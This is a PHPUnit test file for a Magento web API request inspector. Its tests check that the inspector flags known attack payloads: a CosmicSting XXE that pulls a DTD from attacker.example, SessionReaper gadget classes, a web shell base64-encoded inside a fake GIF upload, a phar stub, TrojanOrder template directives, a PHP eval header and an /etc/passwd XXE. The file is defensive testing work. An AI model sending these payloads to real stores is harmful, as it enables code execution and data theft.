<?php

// Copyright (c) 2026 Sam James. Licensed under the Open Software License version 3.0.
// SPDX-License-Identifier: OSL-3.0

declare(strict_types=1);

namespace SamJUK\SecurityWebapi\Test\Unit\Model\Inspector;

use PHPUnit\Framework\TestCase;
use SamJUK\SecurityWebapi\Model\Inspector\Finding;
use SamJUK\SecurityWebapi\Model\Inspector\InspectionRequest;
use SamJUK\SecurityWebapi\Model\Inspector\RequestInspector;
use SamJUK\SecurityWebapi\Model\Inspector\Rule;
use SamJUK\SecurityWebapi\Model\Inspector\RuleSet;

class RequestInspectorTest extends TestCase
{
    private const KEYS = ['customerRepository', 'delegatedStorage', 'session', 'sourceData', 'styles', '__proto__'];

    private RequestInspector $inspector;

    protected function setUp(): void
    {
        $this->inspector = new RequestInspector();
    }

    public function testCosmicStingXxeInJsonValue(): void
    {
        $body = json_encode(['address' => ['totalsReader' => ['collectorList' => ['totalCollector' => [
            'sourceData' => [
                'data' => '<?xml version="1.0" ?><!DOCTYPE r [<!ELEMENT r ANY ><!ENTITY % sp SYSTEM '
                    . '"http://attacker.example/dtd.xml">%sp;%param1;]><r>&exfil;</r>',
                'options' => 16,
            ],
        ]]]]]);

        $rules = $this->rulesHit($this->post('/V1/guest-carts/abc/estimate-shipping-methods', $body));

        $this->assertArrayHasKey(Rule::XML_ENTITY, $rules);
        $this->assertArrayHasKey(Rule::SUSPICIOUS_KEYS, $rules);
        $this->assertStringContainsString('sourceData', $rules[Rule::SUSPICIOUS_KEYS]->snippet);
        $this->assertStringContainsString('<!DOCTYPE', $rules[Rule::XML_ENTITY]->snippet);
    }

    public function testSessionReaperNestedSessionKey(): void
    {
        $body = json_encode(['paymentMethod' => ['paymentData' => ['context' => ['urlBuilder' => [
            'session' => ['sessionConfig' => ['savePath' => 'media/customer_address/s/e']],
        ]]]]]);

        $rules = $this->rulesHit($this->post('/V1/guest-carts/abc/order', $body, 'PUT'));

        $this->assertArrayHasKey(Rule::SUSPICIOUS_KEYS, $rules);
        $this->assertSame(
            'key paymentMethod.paymentData.context.urlBuilder.session',
            $rules[Rule::SUSPICIOUS_KEYS]->snippet
        );
    }

    public function testSessionReaperGadgetClassInValue(): void
    {
        $body = json_encode(['address' => ['customerRepository' => ['delegatedStorage' => [
            'handler' => 'GuzzleHttp\Cookie\FileCookieJar',
        ]]]]);

        $rules = $this->rulesHit($this->post('/V1/guest-carts/abc/shipping-information', $body));

        $this->assertStringContainsString('\\\\', $body, 'json_encode doubles the backslashes on the wire');
        $this->assertArrayHasKey(Rule::PHP_CLASS_REFERENCE, $rules);
        $this->assertArrayHasKey(Rule::SUSPICIOUS_KEYS, $rules);
    }

    public function testStyleSmugglerStylesQueryOnGraphQl(): void
    {
        $query = http_build_query([
            'query' => '{ storeConfig { store_code } }',
            'styles' => ['first' => '1', 'generatorClass' => 'Aws\S3\S3Client', 'region' => 'us-east-1'],
        ]);

        $rules = $this->rulesHit(new InspectionRequest('GET', '/graphql', '', '', $query, [], true));

        $this->assertArrayHasKey(Rule::SUSPICIOUS_KEYS, $rules);
        $this->assertArrayHasKey(Rule::PHP_CLASS_REFERENCE, $rules);
        $this->assertStringContainsString('Aws\S3\S3Client', $rules[Rule::PHP_CLASS_REFERENCE]->snippet);
    }

    public function testClassReferenceInsideGraphQlStringLiteral(): void
    {
        $body = json_encode([
            'query' => 'mutation { setGuestEmailOnCart(input: {cart_id: "Magento\\\\Framework\\\\DataObject", '
                . 'email: "a@example.com"}) { cart { email } } }',
        ]);

        $this->assertArrayHasKey(Rule::PHP_CLASS_REFERENCE, $this->rulesHit($this->post('/graphql', $body)));
    }

    public function testClassReferenceHiddenBehindUnicodeEscapes(): void
    {
        $body = '{"cartItem":{"sku":"Aws\u005cS3\u005cS3Client","qty":1}}';

        $this->assertArrayHasKey(Rule::PHP_CLASS_REFERENCE, $this->rulesHit($this->post('/V1/guest-carts/a/items', $body)));
    }

    public function testPolyShellBase64PhpInFileInfo(): void
    {
        $body = json_encode(['cartItem' => [
            'sku' => 'file-option-product',
            'qty' => 1,
            'quote_id' => 'abc',
            'product_option' => ['extension_attributes' => ['custom_options' => [[
                'option_id' => '5',
                'option_value' => 'file',
                'extension_attributes' => ['file_info' => [
                    'base64_encoded_data' => base64_encode("GIF89a<?php system(\$_GET['c']); ?>"),
                    'type' => 'image/gif',
                    'name' => 'avatar.php.gif',
                ]],
            ]]]],
        ]]);

        $rules = $this->rulesHit($this->post('/V1/guest-carts/abc/items', $body));

        $this->assertSame([Rule::PHP_CODE], array_keys($rules), 'depth 8 is legitimate for file options');
        $this->assertStringStartsWith('base64 base64_encoded_data: GIF89a<?php', $rules[Rule::PHP_CODE]->snippet);
    }

    public function testPharStubInLongBase64Value(): void
    {
        $blob = base64_encode(str_repeat("\x89PNG\x00", 300) . '<?php __HALT_COMPILER(); ?>');
        $body = json_encode(['data' => ['blob' => $blob]]);

        $this->assertArrayHasKey(Rule::PHP_CODE, $this->rulesHit($this->post('/V1/guest-carts/a/items', $body)));
    }

    public function testTrojanOrderTemplateDirective(): void
    {
        $body = json_encode(['addressInformation' => ['shipping_address' => [
            'firstname' => '{{var this.getTemplateFilter().filter(order)}}',
            'lastname' => 'Smith',
            'street' => ['1 High Street'],
            'city' => 'Leeds',
            'postcode' => 'LS1 4AP',
            'country_id' => 'GB',
            'telephone' => '01134960000',
        ]]]);

        $rules = $this->rulesHit($this->post('/V1/guest-carts/abc/shipping-information', $body));

        $this->assertSame([Rule::TEMPLATE_DIRECTIVE], array_keys($rules));
        $this->assertStringContainsString('firstname: {{var this', $rules[Rule::TEMPLATE_DIRECTIVE]->snippet);
    }

    public function testSerializedObjectMarker(): void
    {
        $body = json_encode(['cartItem' => ['sku' => 'O:8:"stdClass":0:{}', 'qty' => 1]]);

        $this->assertArrayHasKey(Rule::SERIALIZED_OBJECT, $this->rulesHit($this->post('/V1/guest-carts/a/items', $body)));
    }

    public function testNormalGuestCartItemIsClean(): void
    {
        $body = json_encode(['cartItem' => ['sku' => '24-MB01', 'qty' => 1, 'quote_id' => 'Xq0wLtVh3sJ2eYh1']]);

        $this->assertSame([], $this->inspect($this->post('/V1/guest-carts/Xq0wLtVh3sJ2eYh1/items', $body)));
    }

    public function testNormalGraphQlProductQueryIsClean(): void
    {
        $body = json_encode([
            'query' => "query ProductSearch(\$search: String!) {\n  products(search: \$search, pageSize: 20) {\n"
                . "    items { name sku price_range { minimum_price { final_price { value currency } } } }\n  }\n}",
            'variables' => ['search' => 'bag'],
            'operationName' => 'ProductSearch',
        ]);

        $this->assertSame([], $this->inspect($this->post('/graphql', $body)));
    }

    public function testGraphQlEscapeSequencesAreNotNamespaces(): void
    {
        $body = json_encode([
            'query' => 'mutation { setShippingAddressesOnCart(input: {cart_id: "abc", shipping_addresses: '
                . '[{address: {street: ["Flat 2\nThe Old Mill\nMill Lane"], firstname: "Ann"}}]}) { cart { id } } }',
        ]);

        $this->assertSame([], $this->inspect($this->post('/graphql', $body)));
    }

    public function testCompanyNameWithBackslashIsClean(): void
    {
        $body = json_encode(['address' => [
            'company' => 'Smith\Jones Ltd',
            'street' => ['Unit 4\5 High Street'],
            'city' => 'Leeds',
            'firstname' => 'Ann',
            'lastname' => "O'Neil",
            'telephone' => '0113 496 0000',
            'postcode' => 'LS1 4AP',
            'country_id' => 'GB',
            'custom_attributes' => [['attribute_code' => 'notes', 'value' => 'Upload C:\Users\Ann\Documents\cv.pdf']],
        ]]);

        $this->assertSame([], $this->inspect($this->post('/V1/guest-carts/abc/billing-address', $body)));
    }

    public function testSvgUploadWithoutPhpIsClean(): void
    {
        $svg = '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" '
            . '"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg xmlns="http://www.w3.org/2000/svg" '
            . 'width="10" height="10"><rect width="10" height="10"/></svg>';
        $body = json_encode(['cartItem' => ['sku' => 'file-option-product', 'qty' => 1, 'product_option' => [
            'extension_attributes' => ['custom_options' => [[
                'option_id' => '5',
                'option_value' => 'file',
                'extension_attributes' => ['file_info' => [
                    'base64_encoded_data' => base64_encode($svg),
                    'type' => 'image/svg+xml',
                    'name' => 'logo.svg',
                ]],
            ]]],
        ]]]);

        $this->assertSame([], $this->inspect($this->post('/V1/guest-carts/abc/items', $body)));
    }

    public function testSuspiciousKeysOnlyOnAnonymousRoutes(): void
    {
        $body = json_encode(['product' => ['styles' => ['first' => 1]]]);

        $this->assertArrayHasKey(Rule::SUSPICIOUS_KEYS, $this->rulesHit($this->post('/V1/guest-carts/a', $body)));
        $this->assertSame([], $this->inspect($this->post('/V1/carts/mine', $body, 'POST', false)));
    }

    public function testNestingDepthOverLimit(): void
    {
        $node = ['leaf' => 'x'];
        for ($i = 0; $i < 10; $i++) {
            $node = ['n' . $i => $node];
        }

        $rules = $this->rulesHit($this->post('/V1/guest-carts/a/items', json_encode($node)));

        $this->assertSame('nesting depth 11, limit 8', $rules[Rule::SUSPICIOUS_KEYS]->snippet);
    }

    public function testOversizedAnonymousBody(): void
    {
        $body = json_encode(['cartItem' => ['sku' => str_repeat('a', 300 * 1024)]]);

        $rules = $this->rulesHit($this->post('/V1/guest-carts/a/items', $body));
        $this->assertSame([Rule::OVERSIZED_ANONYMOUS_BODY], array_keys($rules));
        $this->assertSame([], $this->inspect($this->post('/V1/carts/mine/items', $body, 'POST', false)));
    }

    public function testBodiesOverTwoMegabytesOnlyGetTheSizeRule(): void
    {
        $body = json_encode(['a' => '{{var this}}', 'b' => str_repeat('a', RequestInspector::MAX_SCAN_BYTES)]);

        $this->assertSame([Rule::OVERSIZED_ANONYMOUS_BODY], array_keys($this->rulesHit($this->post('/V1/x', $body))));
        $this->assertSame([], $this->inspect($this->post('/V1/x', $body, 'POST', false)));
    }

    public function testPathologicalInputStaysFast(): void
    {
        $body = json_encode(['a' => str_repeat('a', 1024 * 1024), 'b' => str_repeat('a\\', 200000)]);

        $started = microtime(true);
        $this->inspect($this->post('/V1/x', $body));
        $this->assertLessThan(1.0, microtime(true) - $started);
    }

    public function testRuleSwitchedOffDoesNotReport(): void
    {
        $body = json_encode(['firstname' => '{{var this}}']);
        $rules = new RuleSet([Rule::TEMPLATE_DIRECTIVE => 'off'], self::KEYS, 8, 262144);

        $this->assertSame([], $this->inspector->inspect($this->post('/V1/x', $body), $rules));
    }

    public function testFindingCarriesRuleMode(): void
    {
        $body = json_encode(['firstname' => '{{var this}}']);
        $rules = new RuleSet([Rule::TEMPLATE_DIRECTIVE => 'block'], self::KEYS, 8, 262144);

        $findings = $this->inspector->inspect($this->post('/V1/x', $body), $rules);
        $this->assertSame('block', $findings[0]->mode);
    }

    public function testSnippetMasksSecretsInRawBodies(): void
    {
        $body = 'username=ann&password=hunter2&note={{var this.getTemplateFilter()}}';

        $rules = $this->rulesHit(new InspectionRequest('POST', '/V1/x', $body, 'text/plain', '', [], true));

        $this->assertStringContainsString('password=***', $rules[Rule::TEMPLATE_DIRECTIVE]->snippet);
        $this->assertStringNotContainsString('hunter2', $rules[Rule::TEMPLATE_DIRECTIVE]->snippet);
    }

    public function testSnippetMasksSensitiveJsonField(): void
    {
        $body = json_encode(['customer' => ['email' => 'a@example.com'], 'password' => '{{var this}}']);

        $rules = $this->rulesHit($this->post('/V1/x', $body));

        $this->assertSame('password: ***', $rules[Rule::TEMPLATE_DIRECTIVE]->snippet);
    }

    public function testHeadersAreScanned(): void
    {
        $request = new InspectionRequest('POST', '/graphql', '{"query":"{ cart { id } }"}', 'application/json', '', [
            'Store' => 'default<?php eval($_POST[1]); ?>',
        ], true);

        $this->assertArrayHasKey(Rule::PHP_CODE, $this->rulesHit($request));
    }

    public function testXmlBodyWithDoctype(): void
    {
        $body = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><cartItem><sku>&xxe;</sku></cartItem>';
        $request = new InspectionRequest('POST', '/V1/guest-carts/a/items', $body, 'application/xml', '', [], true);

        $this->assertArrayHasKey(Rule::XML_ENTITY, $this->rulesHit($request));
    }

    public function testPathAllowlist(): void
    {
        $rules = new RuleSet([], self::KEYS, 8, 262144, ['^/V1/integration/', 'broken(']);

        $this->assertTrue($rules->isPathAllowlisted('/V1/integration/admin/token'));
        $this->assertFalse($rules->isPathAllowlisted('/V1/guest-carts'));
        $this->assertSame(['broken('], $rules->getInvalidPathPatterns());
    }

    private function post(string $path, string $body, string $method = 'POST', bool $anonymous = true): InspectionRequest
    {
        return new InspectionRequest($method, $path, $body, 'application/json', '', [], $anonymous);
    }

    /**
     * @return Finding[]
     */
    private function inspect(InspectionRequest $request): array
    {
        return $this->inspector->inspect($request, new RuleSet([], self::KEYS, 8, 262144));
    }

    /**
     * @return array<string, Finding>
     */
    private function rulesHit(InspectionRequest $request): array
    {
        $byRule = [];
        foreach ($this->inspect($request) as $finding) {
            $byRule[$finding->rule] = $finding;
        }
        return $byRule;
    }
}
